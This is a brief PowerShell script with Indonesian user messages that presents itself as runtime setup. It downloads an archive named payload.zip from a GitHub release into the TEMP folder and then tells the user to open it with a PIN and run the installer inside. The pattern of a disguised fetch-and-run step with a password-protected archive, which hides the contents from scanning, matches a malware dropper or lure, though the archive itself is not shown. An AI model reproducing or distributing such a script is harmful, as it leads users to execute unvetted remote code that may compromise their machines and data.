$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-y9.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/oykos-development-hub/peroxy-y9/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
